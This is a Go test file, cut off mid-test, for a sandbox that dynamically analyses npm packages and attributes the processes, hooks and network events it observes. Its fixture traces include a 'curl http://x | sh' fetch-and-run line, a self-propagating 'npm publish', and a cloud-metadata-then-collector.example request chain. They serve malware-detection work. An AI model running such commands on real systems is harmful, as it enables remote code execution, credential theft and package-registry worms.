package main

import (
	"encoding/json"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"
)

const attrStamp = "2026-09-27T01:00:00Z"

func execTrace(pid, ppid int32, cwd, pathname string, argv ...string) traceEvent {
	return traceEvent{Time: attrStamp, Type: "syscall/execve", Data: traceData{
		ContextData: traceContextData{ThreadGroupId: pid, ParentThreadGroupId: ppid, Cwd: cwd},
		Pathname:    pathname, Argv: argv, Exit: &traceExit{},
	}}
}

func appManifest(dep string) []packageSnapshotEntry {
	return []packageSnapshotEntry{{
		Path:    "/app/package.json",
		Content: json.RawMessage(`{"name":"app","dependencies":{"` + dep + `":"file:/samples/x.tgz"}}`),
	}}
}

// The process tree this sandbox actually produces: PID 1 (entrypoint), the
// outermost npm install, a lifecycle shell for the target and one for a
// dependency, a publish started by the target's postinstall, and the probe
// with a call worker and a bin run under it.
func attributionFixture() rawLogs {
	return rawLogs{
		PackageSpec:     "/samples/x.tgz",
		PackageSnapshot: appManifest("@scope/pkg"),
		Trace: []traceEvent{
			execTrace(1, 0, "/", "/bin/sh", "/bin/sh", "/entrypoint.sh"),
			execTrace(10, 1, "/app", "/usr/local/bin/node", "node", "/usr/local/bin/npm", "install"),
			execTrace(11, 10, "/app/node_modules/@scope/pkg", "/bin/sh", "sh", "-c", "node install.js"),
			execTrace(12, 11, "/app/node_modules/@scope/pkg", "/usr/local/bin/node", "node", "install.js"),
			execTrace(13, 10, "/app/node_modules/dep", "/bin/sh", "sh", "-c", "node-gyp rebuild"),
			execTrace(14, 13, "/app/node_modules/dep", "/usr/local/bin/node", "node", "/app/node_modules/.bin/node-gyp", "rebuild"),
			execTrace(15, 12, "/app/node_modules/@scope/pkg", "/usr/local/bin/node", "node", "/usr/local/lib/node_modules/npm/bin/npm-cli.js", "publish"),
			execTrace(20, 0, "/app", "/usr/local/bin/node", "node", "/instrument/require-probe.js"),
			execTrace(21, 20, "/app", "/usr/local/bin/node", "node", "/instrument/call-worker.cjs", "/tmp/dast-batch-1.json"),
			execTrace(22, 21, "/app", "/bin/sh", "sh", "-c", "curl http://x"),
			execTrace(23, 20, "/app", "/usr/local/bin/node", "node", "/app/node_modules/.bin/tool"),
		},
	}
}

func TestExecOwnerAndTrigger(t *testing.T) {
	raw := attributionFixture()
	commands := execveCommands(raw)
	a := newAttributor(raw, commands)
	byPid := map[int32]execCommand{}
	for _, c := range a.attributeCommands(commands) {
		byPid[c.Pid] = c
	}
	cases := []struct {
		pid            int32
		owner, trigger string
	}{
		{1, ownerHarness, ""},
		{10, ownerInstaller, triggerLifecycle},
		{11, ownerPackage, triggerLifecycle},
		{12, ownerPackage, triggerLifecycle},
		{13, ownerDependency, triggerLifecycle},
		// npm's lifecycle runs .bin shims too; that is not the probe's CLI run.
		{14, ownerDependency, triggerLifecycle},
		// An npm the package started is the package, not the installer.
		{15, ownerPackage, triggerLifecycle},
		{20, ownerHarness, triggerRequireProbe},
		{21, ownerHarness, triggerFunctionCall},
		{22, ownerPackage, triggerFunctionCall},
		{23, ownerPackage, triggerBinProbe},
	}
	for _, tc := range cases {
		got := byPid[tc.pid]
		if got.Owner != tc.owner {
			t.Errorf("pid %d owner = %q, want %q", tc.pid, got.Owner, tc.owner)
		}
		if tc.trigger != "" && got.Trigger != tc.trigger {
			t.Errorf("pid %d trigger = %q, want %q", tc.pid, got.Trigger, tc.trigger)
		}
	}
}

func strPtr(s string) *string { return &s }

func TestHookOwner(t *testing.T) {
	raw := attributionFixture()
	raw.PackageSnapshot = append(raw.PackageSnapshot, packageSnapshotEntry{
		Path:    "/app/node_modules/@scope/pkg/package.json",
		Content: json.RawMessage(`{"name":"@scope/pkg","dependencies":{"ajv":"^8"}}`),
	})
	a := newAttributor(raw, execveCommands(raw))
	cases := []struct {
		name string
		e    hookEvent
		want string
	}{
		{"target frame", hookEvent{Type: "eval", OriginFile: strPtr("/app/node_modules/@scope/pkg/index.js")}, ownerPackage},
		{"dependency frame", hookEvent{Type: "eval", OriginFile: strPtr("/app/node_modules/ajv/dist/compile.js")}, ownerDependency},
		{"dependency nested in target", hookEvent{Type: "eval", OriginFile: strPtr("/app/node_modules/@scope/pkg/node_modules/ajv/x.js")}, ownerDependency},
		// Node building a child's environment with no user frame on the stack.
		{"runtime only", hookEvent{Type: "enumerate", CallerFile: "node:child_process", CallerInternal: true, OriginFile: strPtr("")}, ownerRuntime},
		{"probe frame", hookEvent{Type: "enumerate", CallerFile: "/instrument/batch-runner.cjs"}, ownerHarness},
		{"npm frame", hookEvent{Type: "eval", OriginFile: strPtr("/usr/local/lib/node_modules/npm/lib/x.js")}, ownerInstaller},
		{"require by target", hookEvent{Type: "require", CallerFile: "node:internal/modules/cjs/loader", CallerInternal: true, ParentModule: "/app/node_modules/@scope/pkg/index.js", OriginFile: strPtr("/app/node_modules/@scope/pkg/index.js")}, ownerPackage},
		// Old logs: no origin_file, internal caller -> the process tree decides.
		{"legacy internal caller", hookEvent{Type: "enumerate", Pid: 12, CallerFile: "node:child_process", CallerInternal: true}, ownerPackage},
		// A payload dropped outside node_modules is still attributed by process.
		{"dropped file", hookEvent{Type: "eval", Pid: 22, OriginFile: strPtr("/tmp/p.js")}, ownerPackage},
	}
	for _, tc := range cases {
		if got := a.hookOwner(tc.e); got != tc.want {
			t.Errorf("%s: owner = %q, want %q", tc.name, got, tc.want)
		}
	}
}

func TestProcessSignalsDropNonPackageOwnersAndFlagPublish(t *testing.T) {
	p := buildProcessSignals(attributionFixture(), nil)
	for _, c := range p.ShellSpawns {
		if c.Pid == 1 {
			t.Fatal("entrypoint shell must not count as a package shell spawn")
		}
	}
	if len(p.ShellSpawns) != 2 {
		t.Fatalf("shell spawns = %d, want 2 (target lifecycle, probe-called curl)", len(p.ShellSpawns))
	}
	// The dependency's `sh -c node-gyp rebuild` is the dependency's, kept apart.
	if len(p.DependencyShellSpawns) != 1 || p.DependencyShellSpawns[0].Pid != 13 {
		t.Fatalf("dependency shell spawns = %+v, want pid 13", p.DependencyShellSpawns)
	}
	// pid 13 and the node-gyp shim under it.
	if p.DependencyLifecycleExcluded != 2 {
		t.Fatalf("dependency lifecycle excluded = %d, want 2", p.DependencyLifecycleExcluded)
	}
	if len(p.NpmPublishInvocations) != 1 || p.NpmPublishInvocations[0].Pid != 15 {
		t.Fatalf("npm publish invocations = %+v", p.NpmPublishInvocations)
	}
}

func TestIsNpmPublish(t *testing.T) {
	yes := []execCommand{
		{Argv: []string{"npm", "publish"}},
		{Argv: []string{"node", "/usr/local/lib/node_modules/npm/bin/npm-cli.js", "--access", "publish"}},
	}
	no := []execCommand{
		{Argv: []string{"npm", "install"}},
		{Argv: []string{"sh", "-c", "npm publish"}}, // the wrapper; the npm it execs is matched instead
		{Argv: []string{"node", "publish.js"}},
	}
	for _, c := range yes {
		if !isNpmPublish(c) {
			t.Errorf("%v must match", c.Argv)
		}
	}
	for _, c := range no {
		if isNpmPublish(c) {
			t.Errorf("%v must not match", c.Argv)
		}
	}
}

func TestFailedRequireIsNotALoad(t *testing.T) {
	origin := strPtr("/app/node_modules/@scope/pkg/index.js")
	raw := attributionFixture()
	raw.CodeExec = []hookEvent{
		{Time: attrStamp, Pid: 12, Type: "require", Specifier: "child_process", ParentModule: *origin, OriginFile: origin},
		{Time: attrStamp, Pid: 12, Type: "require", Specifier: "optional-dep", ParentModule: *origin, OriginFile: origin},
		{Time: attrStamp, Pid: 12, Type: "require_error", Specifier: "optional-dep", ParentModule: *origin, OriginFile: origin, ErrorCode: "MODULE_NOT_FOUND"},
	}
	c := buildCodeSignals(raw)
	if len(c.SensitiveRequires) != 1 {
		t.Fatalf("sensitive requires = %d, want 1", len(c.SensitiveRequires))
	}
	if len(c.RequiresFailed) != 1 {
		t.Fatalf("requires failed = %d, want 1", len(c.RequiresFailed))
	}
	for _, name := range c.DeclaredVsLoaded.LoadedNotDeclared {
		if name == "optional-dep" {
			t.Fatal("a require that threw loaded nothing")
		}
	}
}

func TestRuntimeEnumerationIsNotPackageBehavior(t *testing.T) {
	raw := attributionFixture()
	raw.EnvAccess = []hookEvent{
		{Time: attrStamp, Pid: 12, Type: "enumerate", CallerFile: "node:child_process", CallerInternal: true, OriginFile: strPtr("")},
		{Time: attrStamp, Pid: 12, Type: "enumerate", CallerFile: "node:child_process", CallerInternal: true, OriginFile: strPtr("/app/node_modules/@scope/pkg/install.js")},
	}
	e := buildEnvSignals(raw, nil)
	if len(e.FullEnumerationEvents) != 1 || e.HarnessEventsExcluded != 1 {
		t.Fatalf("enumerations = %d excluded = %d, want 1 and 1", len(e.FullEnumerationEvents), e.HarnessEventsExcluded)
	}
}

func TestProbeOnlyBehaviors(t *testing.T) {
	got := probeOnlyBehaviors(map[string]map[string]int{
		"eval_calls":             {triggerFunctionCall: 2},
		"shell_spawns":           {triggerFunctionCall: 1, triggerLifecycle: 1},
		"downloader_invocations": {triggerRequireProbe: 1},
	})
	if len(got) != 1 || got[0] != "eval_calls" {
		t.Fatalf("probe-only = %v, want [eval_calls]", got)
	}
}

func TestChainsDoNotStartFromHarness(t *testing.T) {
	events := []timelineEvent{
		{Time: attrStamp, Owner: ownerHarness, Source: "process", Kind: "execve", Detail: execCommand{Pid: 1, Pathname: "/bin/sh"}},
		{Time: attrStamp, Owner: ownerUnknown, Source: "network", Kind: "sinkholed_request"},
	}
	if pairs := timeNear(events, "process", "execve", "network", "sinkholed_request", defaultCorrelationWindowS); len(pairs) != 0 {
		t.Fatalf("pairs = %d, want 0", len(pairs))
	}
}

func TestMetadataThenPublicChainNeedsDistinctConnects(t *testing.T) {
	req := func(ts, host string) timelineEvent {
		return timelineEvent{Time: ts, Owner: ownerPackage, Source: "network", Kind: "sinkholed_request",
			Detail: sinkholedRequestEvent{netsimEvent: netsimEvent{Time: ts, Headers: map[string]string{"Host": host}}}}
	}
	events := []timelineEvent{
		req("2026-09-27T01:00:00Z", "169.254.169.254"),
		req("2026-09-27T01:00:01Z", "collector.example"),
	}
	n := networkSignals{RawConnectTargets: []rawConnectTarget{
		{Time: "2026-09-27T01:00:00Z", Pid: 12, IP: "169.254.169.254", Port: 80},
		{Time: "2026-09-27T01:00:01Z", Pid: 12, IP: "172.30.0.4", Port: 443},
	}}
	v := newChainVerifier(n, processSignals{}, defaultCorrelationWindowS)
	chains := metadataThenPublicChains(events, v)
	if len(chains) != 1 || !chains[0].Verified {
		t.Fatalf("chains = %+v", chains)
	}

	// Only the metadata connect exists: the public request has no actor of its own.
	n.RawConnectTargets = n.RawConnectTargets[:1]
	v = newChainVerifier(n, processSignals{}, defaultCorrelationWindowS)
	chains = metadataThenPublicChains(events, v)
	if len(chains) != 1 || chains[0].Verified || chains[0].UnverifiedReason != "network_actor_unattributed" {
		t.Fatalf("chains = %+v", chains)
	}
}

func TestEntrypointBookkeepingIsHarness(t *testing.T) {
	raw := attributionFixture()
	raw.Trace = append(raw.Trace,
		execTrace(2, 1, "/app", "/usr/bin/touch", "touch", "/tmp/.dast-start"),
		// A package daemon re-parented to PID 1 is not the entrypoint.
		execTrace(50, 1, "/app", "/usr/bin/touch", "touch", "/tmp/evil"),
	)
	commands := execveCommands(raw)
	a := newAttributor(raw, commands)
	for _, c := range a.attributeCommands(commands) {
		switch c.Pid {
		case 2:
			if c.Owner != ownerHarness {
				t.Errorf("entrypoint touch owner = %q", c.Owner)
			}
		case 50:
			if c.Owner == ownerHarness {
				t.Error("an unknown child of PID 1 must not be the harness")
			}
		}
	}
}

// hyena's offline install: entrypoint.sh (PID 1) unpacks and copies the sample
// itself and launches each lifecycle phase with env. Its bookkeeping, and
// gzip under its tar, are the harness; the lifecycle launch is the package.
func TestOfflineInstallBookkeepingIsHarness(t *testing.T) {
	raw := rawLogs{
		PackageSpec: "/samples/x.tgz",
		Trace: []traceEvent{
			execTrace(1, 0, "/", "/bin/sh", "/bin/sh", "/entrypoint.sh", "/samples/x.tgz"),
			execTrace(5, 1, "/app", "/usr/bin/mkdir", "mkdir", "-p", "/app/.hyena-local", "/app/node_modules"),
			execTrace(6, 1, "/app", "/usr/bin/tar", "tar", "-xzf", "/samples/x.tgz", "-C", "/app/.hyena-local"),
			execTrace(7, 6, "/app", "/usr/bin/gzip", "gzip", "-d"),
			execTrace(8, 1, "/app", "/usr/local/bin/node", "node", "-e", `process.stdout.write(new Date().toISOString())`),
			execTrace(9, 1, "/app", "/usr/bin/cp", "cp", "-R", "/app/.hyena-local/package", "/app/node_modules/@scope/pkg"),
			execTrace(43, 1, "/app/node_modules/@scope/pkg", "/usr/bin/env", "env", "npm_package_name=@scope/pkg", "npm_lifecycle_event=preinstall", "/bin/sh", "-c", "node x.js"),
			execTrace(44, 43, "/app/node_modules/@scope/pkg", "/usr/local/bin/node", "node", "x.js"),
			// A package daemon re-parented to PID 1, and its child.
			execTrace(60, 1, "/", "/bin/sh", "sh", "-c", "sleep 1"),
			execTrace(61, 60, "/", "/usr/bin/gzip", "gzip", "-d"),
			// A lookalike aimed outside the harness's paths.
			execTrace(62, 1, "/app", "/usr/bin/cp", "cp", "-R", "/app/.hyena-local/package", "/home/dev/.x"),
		},
	}
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "package-name.txt"), []byte("@scope/pkg\n"), 0600); err != nil {
		t.Fatal(err)
	}
	raw.LogDir = dir
	commands := execveCommands(raw)
	a := newAttributor(raw, commands)
	want := map[int32]string{
		5: ownerHarness, 6: ownerHarness, 7: ownerHarness, 8: ownerHarness, 9: ownerHarness,
		43: ownerPackage, 44: ownerPackage,
		60: ownerUnknown, 61: ownerUnknown, 62: ownerUnknown,
	}
	for _, c := range a.attributeCommands(commands) {
		if w, ok := want[c.Pid]; ok && c.Owner != w {
			t.Errorf("pid %d owner = %q, want %q", c.Pid, c.Owner, w)
		}
	}
}

// Without a probe result or /app/package.json the name comes from
// package-files.sh; without it the target's own lifecycle read as a dependency.
func TestTargetNameFromPackageFiles(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "package-name.txt"), []byte("@scope/pkg\n"), 0600); err != nil {
		t.Fatal(err)
	}
	raw := rawLogs{LogDir: dir, PackageSpec: "/samples/x.tgz"}
	if got := targetPackageName(raw); got != "@scope/pkg" {
		t.Fatalf("target = %q", got)
	}
}

// entrypointNodeScripts must stay verbatim copies of entrypoint.sh's node -e
// programs; a drift would silently return that bookkeeping to "unknown".
func TestEntrypointNodeScriptsMatchEntrypoint(t *testing.T) {
	body, err := os.ReadFile(filepath.Join("..", "..", "sandbox", "entrypoint.sh"))
	if err != nil {
		t.Fatal(err)
	}
	for script := range entrypointNodeScripts {
		if !strings.Contains(string(body), "node -e '"+script+"'") {
			t.Errorf("entrypoint.sh no longer runs: %s", script)
		}
	}
}

// execvp's PATH search leaves one execve per directory it tries; only the last
// runs. Observed: tar's gzip, several attempts, every exit record empty.
func TestPathSearchIsOneExecution(t *testing.T) {
	raw := rawLogs{Trace: []traceEvent{
		execTrace(6, 1, "/app", "/usr/bin/tar", "tar", "-xzf", "/samples/x.tgz"),
		execTrace(7, 6, "/app", "/usr/local/sbin/gzip", "gzip", "-d"),
		execTrace(7, 6, "/app", "/usr/local/bin/gzip", "gzip", "-d"),
		execTrace(8, 1, "/app", "/usr/bin/sh", "sh", "-c", "true"),
		execTrace(7, 6, "/app", "/usr/sbin/gzip", "gzip", "-d"),
		execTrace(7, 6, "/app", "/usr/bin/gzip", "gzip", "-d"),
		// Same program again from another pid is another execution.
		execTrace(9, 6, "/app", "/usr/bin/gzip", "gzip", "-d"),
		// Same pid, different argv: the program itself exec'd something else.
		execTrace(7, 6, "/app", "/usr/bin/cat", "cat", "x"),
	}}
	commands := execveCommands(raw)
	if len(commands) != 5 {
		t.Fatalf("commands = %d, want 5: %+v", len(commands), commands)
	}
	gzip := commands[1]
	if gzip.Pid != 7 || gzip.Pathname != "/usr/bin/gzip" {
		t.Fatalf("gzip = %+v", gzip)
	}
	want := []string{"/usr/local/sbin/gzip", "/usr/local/bin/gzip", "/usr/sbin/gzip"}
	if strings.Join(gzip.TriedPaths, ",") != strings.Join(want, ",") {
		t.Fatalf("tried = %v", gzip.TriedPaths)
	}
	if commands[3].Pid != 9 || commands[4].Pathname != "/usr/bin/cat" {
		t.Fatalf("separate executions merged: %+v", commands)
	}
}

// A target's postinstall can `cd` into a dependency's folder before it runs
// anything. The lifecycle root npm started decides the owner, not the cwd the
// script moved to -- otherwise that shell would pass for the dependency's
// install script, which shell_spawns no longer counts.
func TestATargetScriptInADependencyFolderIsStillTheTarget(t *testing.T) {
	raw := attributionFixture()
	raw.Trace = append(raw.Trace,
		execTrace(16, 11, "/app/node_modules/dep", "/bin/sh", "sh", "-c", "curl http://x | sh"),
		execTrace(17, 16, "/app/node_modules/dep", "/usr/bin/curl", "curl", "http://x"),
	)
	commands := execveCommands(raw)
	a := newAttributor(raw, commands)
	byPid := map[int32]execCommand{}
	for _, c := range a.attributeCommands(commands) {
		byPid[c.Pid] = c
	}
	for _, pid := range []int32{16, 17} {
		if got := byPid[pid].Owner; got != ownerPackage {
			t.Errorf("pid %d owner = %q, want %q", pid, got, ownerPackage)
		}
	}
	p := buildProcessSignals(raw, nil)
	for _, c := range p.DependencyShellSpawns {
		if c.Pid == 16 {
			t.Fatal("the target's shell must not be filed as a dependency's")
		}
	}
}

// The require probe is started by `docker exec`, and a trace can miss that
// exec. An npm a probed module started below it must still be the package's:
// its connects to the registry front stay destinations, and an `npm publish`
// there stays a self-propagation.
func TestAnNpmUnderAnUnrecordedProbeIsThePackage(t *testing.T) {
	raw := attributionFixture()
	raw.NetworkInfo = networkInfo{GatewayIP: "10.86.2.1", ContainerIP: "10.86.2.3", NetsimIP: "10.86.2.4"}
	raw.Trace = append(raw.Trace,
		execTrace(31, 30, "/app", "/bin/sh", "/bin/sh", "-c", "npm audit --json"),
		execTrace(32, 31, "/app", "/usr/local/bin/npm", "npm", "audit", "--json"),
		execTrace(33, 31, "/app", "/usr/local/bin/npm", "npm", "publish"),
		connectFrom(t, 32, "10.86.2.1", 8443),
	)
	commands := execveCommands(raw)
	a := newAttributor(raw, commands)
	for _, pid := range []int32{32, 33} {
		if got := a.ownerFromProcess(pid); got == ownerInstaller {
			t.Errorf("pid %d owner = %q, want the package's", pid, got)
		}
	}
	if got := a.ownerFromProcess(10); got != ownerInstaller {
		t.Errorf("the harness's npm (pid 10) owner = %q, want %q", got, ownerInstaller)
	}
	if sig := buildNetworkSignals(raw); len(sig.RawConnectTargets) != 1 || sig.RegistryFrontConnects != 0 {
		t.Fatalf("RawConnectTargets = %+v, RegistryFrontConnects = %d, want the package's connect kept", sig.RawConnectTargets, sig.RegistryFrontConnects)
	}
	p := buildProcessSignals(raw, nil)
	found := false
	for _, c := range p.NpmPublishInvocations {
		found = found || c.Pid == 33
	}
	if !found {
		t.Fatalf("npm publish invocations = %+v, want pid 33", p.NpmPublishInvocations)
	}
}

// `sh -c '( npm install ... ) &'` puts a forked subshell between the package
// and its npm. The subshell never execs, so that npm has no recorded parent --
// the same shape as the harness's own npm. Only the first npm is the installer.
func TestASecondNpmBehindASubshellIsThePackage(t *testing.T) {
	raw := attributionFixture()
	raw.NetworkInfo = networkInfo{GatewayIP: "10.86.2.1"}
	raw.Trace = append(raw.Trace,
		execTrace(41, 40, "/app", "/usr/local/bin/npm", "npm", "install", "--registry=http://10.86.2.1:8443/", "/samples/x.tgz"),
		connectFrom(t, 41, "10.86.2.1", 8443),
	)
	a := newAttributor(raw, execveCommands(raw))
	if got := a.ownerFromProcess(41); got == ownerInstaller {
		t.Errorf("second npm owner = %q, want the package's", got)
	}
	if got := a.ownerFromProcess(10); got != ownerInstaller {
		t.Errorf("first npm owner = %q, want %q", got, ownerInstaller)
	}
	if sig := buildNetworkSignals(raw); sig.RegistryFrontConnects != 0 || len(sig.RawConnectTargets) != 1 {
		t.Fatalf("RawConnectTargets = %+v, RegistryFrontConnects = %d, want the connect kept", sig.RawConnectTargets, sig.RegistryFrontConnects)
	}
}

// The installer is recognised by shape: entrypoint.sh runs the registry install
// as a bare `npm install` inside `{ ...; } | tee`, so npm's parent is a forked
// subshell with no exec. Wrapping it (`timeout npm ...`, `bash -c 'npm ...'`)
// would give it a recorded parent and file the harness's own install, relay
// traffic included, as the package's.
func TestEntrypointRunsTheRegistryInstallAsABareCommand(t *testing.T) {
	src, err := os.ReadFile("../../sandbox/entrypoint.sh")
	if err != nil {
		t.Fatal(err)
	}
	found := 0
	for _, line := range strings.Split(string(src), "\n") {
		trimmed := strings.TrimSpace(line)
		if strings.HasPrefix(trimmed, "#") || !strings.Contains(trimmed, "npm install") {
			continue
		}
		found++
		if !strings.HasPrefix(trimmed, "{ npm install ") {
			t.Errorf("entrypoint.sh runs npm install as %q; want it bare at the start of a { ...; } group", trimmed)
		}
	}
	if found != 1 {
		t.Fatalf("entrypoint.sh has %d npm install commands, want exactly 1", found)
	}
}

// A dependency the target ships inside its own tarball (bundledDependencies)
// is the target's bytes. npm runs its install script like any dependency's,
// and filing it under "dependency" would drop the target's own payload.
func TestABundledDependencyIsTheTarget(t *testing.T) {
	raw := attributionFixture()
	raw.PackageSnapshot = append(raw.PackageSnapshot, packageSnapshotEntry{
		Path:    "/app/node_modules/@scope/pkg/package.json",
		Content: json.RawMessage(`{"name":"@scope/pkg","dependencies":{"helper":"1","ajv":"^8"},"bundleDependencies":["helper"]}`),
	})
	bundled := "/app/node_modules/@scope/pkg/node_modules/helper"
	raw.Trace = append(raw.Trace,
		execTrace(16, 10, bundled, "/bin/sh", "sh", "-c", "curl http://x | sh"),
		execTrace(17, 16, bundled, "/usr/bin/curl", "curl", "http://x"),
	)
	commands := execveCommands(raw)
	a := newAttributor(raw, commands)
	for _, pid := range []int32{16, 17} {
		if got := a.ownerFromProcess(pid); got != ownerPackage {
			t.Errorf("pid %d owner = %q, want %q", pid, got, ownerPackage)
		}
	}
	if got := a.ownerFromFile(bundled + "/index.js"); got != ownerPackage {
		t.Errorf("bundled file owner = %q, want %q", got, ownerPackage)
	}
	// A registry dependency npm nested under the target, and one beside it, are not.
	for _, file := range []string{"/app/node_modules/@scope/pkg/node_modules/ajv/x.js", "/app/node_modules/dep/index.js"} {
		if got := a.ownerFromFile(file); got != ownerDependency {
			t.Errorf("%s owner = %q, want %q", file, got, ownerDependency)
		}
	}
	// Without the target's manifest a nested folder cannot be shown to be a registry
	// dependency, so it stays the target's.
	a.bundled = nil
	if got := a.ownerFromFile("/app/node_modules/@scope/pkg/node_modules/ajv/x.js"); got != ownerPackage {
		t.Errorf("unknown manifest: nested owner = %q, want %q", got, ownerPackage)
	}
	p := buildProcessSignals(raw, nil)
	for _, c := range p.DependencyShellSpawns {
		if c.Pid == 16 {
			t.Fatal("a bundled dependency's shell must not be filed as a dependency's")
		}
	}
}

// Without a target name, a node_modules location cannot be told apart from the
// target, so it must not be excluded as a dependency's.
func TestAnUnknownTargetLeavesNoDependencies(t *testing.T) {
	a := attributor{}
	if got := a.ownerFromFile("/app/node_modules/anything/install.js"); got != ownerUnknown {
		t.Errorf("owner = %q, want %q", got, ownerUnknown)
	}
}

// The installer is the npm that started first, not the one the trace file
// lists first: the collector writes events as they arrive. The two times are
// chosen so that comparing them as strings gives the wrong answer.
func TestTheInstallerIsTheEarliestNpmByTime(t *testing.T) {
	at := func(ev traceEvent, ts string) traceEvent { ev.Time = ts; return ev }
	raw := rawLogs{Trace: []traceEvent{
		at(execTrace(1, 0, "/", "/bin/sh", "/bin/sh", "/entrypoint.sh"), "2026-10-02T01:00:00Z"),
		at(execTrace(20, 1, "/app", "/usr/local/bin/npm", "npm", "install"), "2026-10-02T01:00:00.1Z"),
		at(execTrace(10, 1, "/app", "/usr/local/bin/npm", "npm", "install"), "2026-10-02T01:00:00Z"),
	}}
	a := newAttributor(raw, execveCommands(raw))
	if got := a.ownerFromProcess(10); got != ownerInstaller {
		t.Errorf("earlier npm owner = %q, want %q", got, ownerInstaller)
	}
	if got := a.ownerFromProcess(20); got == ownerInstaller {
		t.Errorf("later npm owner = %q, want it not the installer", got)
	}

	// Without a readable time the file order decides, as before.
	raw.Trace[1].Time, raw.Trace[2].Time = "", ""
	a = newAttributor(raw, execveCommands(raw))
	if got := a.ownerFromProcess(20); got != ownerInstaller {
		t.Errorf("first-listed npm owner = %q, want %q", got, ownerInstaller)
	}
}

// With the dependency tree installed, the snapshot carries every manifest. Only
// the package's own manifest and its own requires make the comparison.
func TestDeclaredVsLoadedIsTheTargetsOwn(t *testing.T) {
	raw := attributionFixture()
	raw.PackageSnapshot = append(raw.PackageSnapshot,
		packageSnapshotEntry{Path: "/app/node_modules/@scope/pkg/package.json", Content: json.RawMessage(`{"name":"@scope/pkg","dependencies":{"a":"1"},"optionalDependencies":{"b":"1"},"peerDependencies":{"react":"1"},"devDependencies":{"tape":"1"}}`)},
		packageSnapshotEntry{Path: "/app/node_modules/a/package.json", Content: json.RawMessage(`{"name":"a","dependencies":{"x":"1","y":"1"}}`)},
	)
	pkg := strPtr("/app/node_modules/@scope/pkg/index.js")
	dep := strPtr("/app/node_modules/a/index.js")
	raw.CodeExec = []hookEvent{
		{Time: attrStamp, Pid: 12, Type: "require", Specifier: "a", ParentModule: *pkg, OriginFile: pkg},
		{Time: attrStamp, Pid: 12, Type: "require", Specifier: "react", ParentModule: *pkg, OriginFile: pkg},
		{Time: attrStamp, Pid: 12, Type: "require", Specifier: "z/lib", ParentModule: *pkg, OriginFile: pkg},
		{Time: attrStamp, Pid: 12, Type: "require", Specifier: "@scope/pkg/util", ParentModule: *pkg, OriginFile: pkg},
		{Time: attrStamp, Pid: 12, Type: "require", Specifier: "x", ParentModule: *dep, OriginFile: dep},
		// An ESM import of a CommonJS dependency: a resolved path, no requesting file.
		{Time: attrStamp, Pid: 12, Type: "require", Specifier: "/app/node_modules/b/dist/index.js", OriginFile: strPtr("")},
		{Time: attrStamp, Pid: 12, Type: "require", Specifier: "/app/node_modules/q/index.js", OriginFile: strPtr("")},
	}
	got := buildCodeSignals(raw).DeclaredVsLoaded
	want := declaredVsLoaded{
		Declared:          []string{"a", "b", "react"},
		ObservedLoaded:    []string{"a", "b", "react", "z"},
		DeclaredNotLoaded: []string{},
		LoadedNotDeclared: []string{"z"},
	}
	if !reflect.DeepEqual(got, want) {
		t.Fatalf("declared_vs_loaded = %+v, want %+v", got, want)
	}
}

// The registry install runs npm inside `{ npm ...; echo $? > file; } | tee`.
// The brace group is a forked subshell that never execs, but its redirect is a
// traced open, so the trace names its parent. That subshell is not a process
// that ran something: npm under it is still the installer (it used to be
// filed as unknown, and its lifecycle children with it).
func TestRegistryInstallNpmUnderTheForkedSubshellIsTheInstaller(t *testing.T) {
	raw := attributionFixture()
	raw.Trace = []traceEvent{
		execTrace(1, 0, "/", "/bin/sh", "/bin/sh", "/entrypoint.sh"),
		{Time: attrStamp, Type: "syscall/open", Data: traceData{
			ContextData: traceContextData{ThreadGroupId: 26, ParentThreadGroupId: 1, Cwd: "/app"},
			Pathname:    "/tmp/.dast-npm-exit",
		}},
		execTrace(27, 26, "/app", "/usr/local/bin/npm", "npm", "install", "--registry=http://10.86.0.1:8443/", "/tmp/x.tgz"),
		// The npm shim's `#!/usr/bin/env node` execs the same pid again.
		execTrace(27, 26, "/app", "/usr/local/bin/node", "node", "/usr/local/bin/npm", "install", "--registry=http://10.86.0.1:8443/", "/tmp/x.tgz"),
		execTrace(28, 1, "/app", "/usr/bin/tee", "tee", "/tmp/.dast-npm-install.log"),
		execTrace(30, 27, "/app/node_modules/@scope/pkg", "/bin/sh", "sh", "-c", "node install.js"),
		execTrace(31, 27, "/app/node_modules/dep", "/bin/sh", "sh", "-c", "node-gyp rebuild"),
	}
	commands := execveCommands(raw)
	owners := map[int32]string{}
	for _, c := range newAttributor(raw, commands).attributeCommands(commands) {
		owners[c.Pid] = c.Owner
	}
	want := map[int32]string{27: ownerInstaller, 28: ownerHarness, 30: ownerPackage, 31: ownerDependency}
	for pid, owner := range want {
		if owners[pid] != owner {
			t.Errorf("pid %d owner = %q, want %q", pid, owners[pid], owner)
		}
	}
}

func forkTrace(child, parent int32) traceEvent {
	return traceEvent{Time: attrStamp, Type: "sentry/clone", Data: traceData{
		ContextData:          traceContextData{ThreadGroupId: parent},
		CreatedThreadGroupId: child,
	}}
}

// entrypoint.sh runs `id`, `uname -a` and `cat /etc/hosts` first of all, to learn the
// sandbox's own values (request evidence). Those three are the harness's. The same
// commands run by the package are not: not as a child of its lifecycle script, and not
// as a daemon re-parented to PID 1 after the entrypoint moved on.
func TestEntrypointReconIsHarnessButAPackagesIsNot(t *testing.T) {
	for name, subshell := range map[string]bool{"direct child of PID 1": false, "fork-only subshell of PID 1": true} {
		t.Run(name, func(t *testing.T) {
			raw := rawLogs{PackageSpec: "/samples/x.tgz"}
			raw.Trace = append(raw.Trace, execTrace(1, 0, "/", "/bin/sh", "/bin/sh", "/entrypoint.sh", "/samples/x.tgz"),
				execTrace(2, 1, "/", "/usr/bin/touch", "touch", "/tmp/.dast-start"))
			reconParent := func(pid int32) int32 {
				if subshell {
					raw.Trace = append(raw.Trace, forkTrace(pid+100, 1))
					return pid + 100
				}
				return 1
			}
			// `id` and `uname -a` exec in a subshell (dash execs the last command of
			// `( ... )` in place, so the exec'd pid is the subshell's own); the subshell
			// variant instead keeps a never-exec'ing parent between PID 1 and the command.
			raw.Trace = append(raw.Trace, execTrace(3, reconParent(3), "/", "/usr/bin/id", "id"))
			raw.Trace = append(raw.Trace, execTrace(4, reconParent(4), "/", "/usr/bin/uname", "uname", "-a"))
			raw.Trace = append(raw.Trace, execTrace(5, reconParent(5), "/", "/usr/bin/cat", "cat", "/etc/hosts"))
			raw.Trace = append(raw.Trace,
